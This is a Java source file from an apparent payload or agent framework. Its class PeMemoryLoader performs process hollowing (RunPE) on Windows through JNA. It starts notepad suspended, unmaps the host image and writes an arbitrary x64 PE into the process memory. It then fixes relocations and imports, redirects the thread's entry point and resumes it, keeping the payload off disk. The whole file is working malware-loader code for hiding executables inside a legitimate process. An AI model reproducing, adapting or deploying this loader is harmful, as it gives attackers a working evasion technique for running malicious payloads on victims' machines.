package dev.jbootstrap.payload.mem;

import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.charset.StandardCharsets;
import java.util.Locale;

import com.sun.jna.Memory;
import com.sun.jna.Pointer;
import com.sun.jna.platform.win32.WinBase;
import com.sun.jna.platform.win32.WinDef.HMODULE;

import dev.jbootstrap.payload.api.DevLog;

/**
 * RunPE / process hollowing via JNA — <b>diskless for the payload</b>.
 * PE bytes go only through {@code VirtualAllocEx}/{@code WriteProcessMemory}
 * into a suspended host (system notepad). No temp .exe for the payload.
 */
public final class PeMemoryLoader {

    private static final int MAX_PE_BYTES = 64 * 1024 * 1024;

    private PeMemoryLoader() {}

    public record Result(boolean ok, Integer pid, String message) {}

    public static Result loadAndRun(byte[] peBytes, String displayName) {
        String label = displayName == null || displayName.isBlank() ? "pe.exe" : displayName;
        if (peBytes == null || peBytes.length == 0) {
            return new Result(false, null, "empty payload");
        }
        if (peBytes.length > MAX_PE_BYTES) {
            return new Result(false, null, "PE exceeds 64 MiB limit");
        }
        String os = System.getProperty("os.name", "").toLowerCase(Locale.ROOT);
        if (!os.contains("windows")) {
            return new Result(false, null, "in-memory PE load is Windows-only");
        }
        if (!WinProcessMemory.isHost64()) {
            return new Result(false, null, "64-bit agent required for in-memory PE");
        }

        WinBase.PROCESS_INFORMATION pi = null;
        boolean resumed = false;
        try {
            PeImage pe = PeImage.parse(peBytes);
            if (!pe.isAmd64()) {
                return new Result(false, null, "only x64 PE (machine=0x" + Integer.toHexString(pe.machine) + ")");
            }
            if (!pe.pe32Plus) {
                return new Result(false, null, "PE32+ required");
            }

            DevLog.info("fs", "RunPE parse ok sizeOfImage=" + pe.sizeOfImage
                    + " ep=0x" + Integer.toHexString(pe.entryPointRva)
                    + " gui=" + pe.isGui() + " file=" + peBytes.length);

            byte[] image = pe.buildImageBuffer();
            // raw file bytes no longer needed for mapping work
            peBytes = null;

            String host = WinProcessMemory.hollowHostPath();
            pi = WinProcessMemory.createSuspended(host, pe.isGui());
            int pid = pi.dwProcessId != null ? pi.dwProcessId.intValue() : 0;
            DevLog.info("fs", "RunPE host suspended pid=" + pid);

            Memory ctx = WinProcessMemory.getThreadContext(pi.hThread);
            long peb = ctx.getLong(WinProcessMemory.CTX_RDX);
            if (peb == 0) {
                throw new PeLoadException("PEB pointer is 0 (bad thread context)");
            }
            long hostImageBase = WinProcessMemory.readRemoteU64(pi.hProcess, peb + 0x10);
            DevLog.info("fs", "RunPE peb=0x" + Long.toHexString(peb)
                    + " hostBase=0x" + Long.toHexString(hostImageBase));

            int unmap = WinProcessMemory.Ntdll.INSTANCE.NtUnmapViewOfSection(
                    pi.hProcess, Pointer.createConstant(hostImageBase));
            if (unmap != 0) {
                DevLog.info("fs", "RunPE NtUnmap status=0x" + Integer.toHexString(unmap)
                        + " (continuing — will relocate if needed)");
            }

            long remoteBase;
            try {
                Pointer alloc = WinProcessMemory.virtualAllocEx(pi.hProcess, pe.imageBase, pe.sizeOfImage);
                remoteBase = Pointer.nativeValue(alloc);
            } catch (PeLoadException preferredFail) {
                Pointer alloc = WinProcessMemory.virtualAllocEx(pi.hProcess, 0, pe.sizeOfImage);
                remoteBase = Pointer.nativeValue(alloc);
            }
            DevLog.info("fs", "RunPE remoteBase=0x" + Long.toHexString(remoteBase));

            applyRelocations(image, pe, pe.imageBase, remoteBase);
            resolveImports(image, pe);
            patchImageBase(image, pe, remoteBase);

            WinProcessMemory.writeProcess(pi.hProcess, remoteBase, image, 0, pe.sizeOfImage);
            WinProcessMemory.writeRemoteU64(pi.hProcess, peb + 0x10, remoteBase);

            long entry = remoteBase + (pe.entryPointRva & 0xFFFFFFFFL);
            ctx.setLong(WinProcessMemory.CTX_RIP, entry);
            WinProcessMemory.setThreadContext(pi.hThread, ctx);
            WinProcessMemory.resume(pi.hThread);
            resumed = true;

            // Give the payload a moment — if it dies instantly, report that.
            boolean alive = WinProcessMemory.stillAlive(pi.hProcess, 600);
            if (!alive) {
                Integer code = WinProcessMemory.exitCode(pi.hProcess);
                return new Result(false, pid, "process died immediately exit="
                        + code + " (" + label + ") — PE incompatible with RunPE (TLS/CFG/delay-load?)");
            }

            return new Result(true, pid, "started in-memory pid=" + pid
                    + " base=0x" + Long.toHexString(remoteBase) + " (" + label + ")");
        } catch (PeLoadException e) {
            if (pi != null && !resumed) {
                WinProcessMemory.kill(pi);
            }
            return new Result(false, null, e.getMessage());
        } catch (OutOfMemoryError e) {
            if (pi != null && !resumed) {
                WinProcessMemory.kill(pi);
            }
            return new Result(false, null, "Java heap space — increase -Xmx (need ~2x SizeOfImage)");
        } catch (Throwable e) {
            if (pi != null && !resumed) {
                WinProcessMemory.kill(pi);
            }
            return new Result(false, null, "RunPE failed: " + e.getClass().getSimpleName() + ": " + e.getMessage());
        } finally {
            if (pi != null) {
                WinProcessMemory.closeProcessHandles(pi);
            }
        }
    }

    private static void patchImageBase(byte[] image, PeImage pe, long remoteBase) {
        int peOff = readU32(image, 0x3C);
        int opt = peOff + 24;
        writeU64(image, opt + 24, remoteBase);
    }

    /** Relocations operate on mapped image: RVA == offset. */
    private static void applyRelocations(byte[] image, PeImage pe, long oldBase, long newBase)
            throws PeLoadException {
        long delta = newBase - oldBase;
        if (delta == 0 || pe.relocDirRva == 0 || pe.relocDirSize == 0) {
            return;
        }
        int pos = pe.relocDirRva;
        int end = pos + pe.relocDirSize;
        if (end > image.length) {
            throw new PeLoadException("reloc directory out of image");
        }
        while (pos + 8 <= end) {
            int pageRva = readU32(image, pos);
            int blockSize = readU32(image, pos + 4);
            if (blockSize < 8) {
                break;
            }
            int count = (blockSize - 8) / 2;
            for (int i = 0; i < count; i++) {
                int entry = readU16(image, pos + 8 + i * 2);
                int type = entry >>> 12;
                int rva = pageRva + (entry & 0x0FFF);
                if (type == 0) {
                    continue;
                }
                if (type == 10) { // DIR64
                    if (rva + 8 <= image.length) {
                        writeU64(image, rva, readU64(image, rva) + delta);
                    }
                } else if (type == 3) { // HIGHLOW
                    if (rva + 4 <= image.length) {
                        writeU32(image, rva, (int) ((readU32(image, rva) & 0xFFFFFFFFL) + delta));
                    }
                }
            }
            pos += blockSize;
        }
    }

    /** Resolve IAT using local LoadLibrary/GetProcAddress (system DLL ASLR is shared). */
    private static void resolveImports(byte[] image, PeImage pe) throws PeLoadException {
        if (pe.importDirRva == 0) {
            return;
        }
        int d = pe.importDirRva;
        while (d + 20 <= image.length) {
            int originalFirstThunk = readU32(image, d);
            int nameRva = readU32(image, d + 12);
            int firstThunk = readU32(image, d + 16);
            if (nameRva == 0 && firstThunk == 0) {
                break;
            }
            if (nameRva <= 0 || nameRva >= image.length) {
                d += 20;
                continue;
            }
            String dllName = readCString(image, nameRva);
            HMODULE mod = WinProcessMemory.Kernel32Extra.INSTANCE.LoadLibrary(dllName);
            if (mod == null) {
                int err = com.sun.jna.platform.win32.Kernel32.INSTANCE.GetLastError();
                throw new PeLoadException("LoadLibrary failed: " + dllName + " err=" + err
                        + (err == 126 ? " (DLL not on PATH / app-local dependency)" : ""));
            }

            int iltRva = originalFirstThunk != 0 ? originalFirstThunk : firstThunk;
            int iatRva = firstThunk;
            if (iltRva <= 0 || iatRva <= 0) {
                d += 20;
                continue;
            }

            int idx = 0;
            while (true) {
                int iltOff = iltRva + idx * 8;
                int iatOff = iatRva + idx * 8;
                if (iltOff + 8 > image.length || iatOff + 8 > image.length) {
                    break;
                }
                long thunkVal = readU64(image, iltOff);
                if (thunkVal == 0) {
                    break;
                }
                Pointer proc;
                if ((thunkVal & 0x8000000000000000L) != 0) {
                    int ord = (int) (thunkVal & 0xFFFF);
                    proc = WinProcessMemory.Kernel32Extra.INSTANCE.GetProcAddress(
                            mod, Pointer.createConstant(ord));
                } else {
                    int hintNameRva = (int) (thunkVal & 0x7FFFFFFF);
                    if (hintNameRva + 3 >= image.length) {
                        throw new PeLoadException("bad import name RVA in " + dllName);
                    }
                    String fn = readCString(image, hintNameRva + 2);
                    proc = WinProcessMemory.Kernel32Extra.INSTANCE.GetProcAddress(mod, fn);
                    if (proc == null) {
                        throw new PeLoadException("GetProcAddress failed: " + dllName + "!" + fn);
                    }
                }
                if (proc == null) {
                    throw new PeLoadException("GetProcAddress failed (ordinal) in " + dllName);
                }
                writeU64(image, iatOff, Pointer.nativeValue(proc));
                idx++;
                if (idx > 100_000) {
                    throw new PeLoadException("import table runaway in " + dllName);
                }
            }
            d += 20;
        }
    }

    private static String readCString(byte[] data, int off) {
        int end = off;
        while (end < data.length && data[end] != 0) {
            end++;
        }
        return new String(data, off, end - off, StandardCharsets.US_ASCII);
    }

    private static int readU16(byte[] data, int off) {
        return ByteBuffer.wrap(data).order(ByteOrder.LITTLE_ENDIAN).getShort(off) & 0xFFFF;
    }

    private static int readU32(byte[] data, int off) {
        return ByteBuffer.wrap(data).order(ByteOrder.LITTLE_ENDIAN).getInt(off);
    }

    private static long readU64(byte[] data, int off) {
        return ByteBuffer.wrap(data).order(ByteOrder.LITTLE_ENDIAN).getLong(off);
    }

    private static void writeU32(byte[] data, int off, int value) {
        ByteBuffer.wrap(data).order(ByteOrder.LITTLE_ENDIAN).putInt(off, value);
    }

    private static void writeU64(byte[] data, int off, long value) {
        ByteBuffer.wrap(data).order(ByteOrder.LITTLE_ENDIAN).putLong(off, value);
    }
}
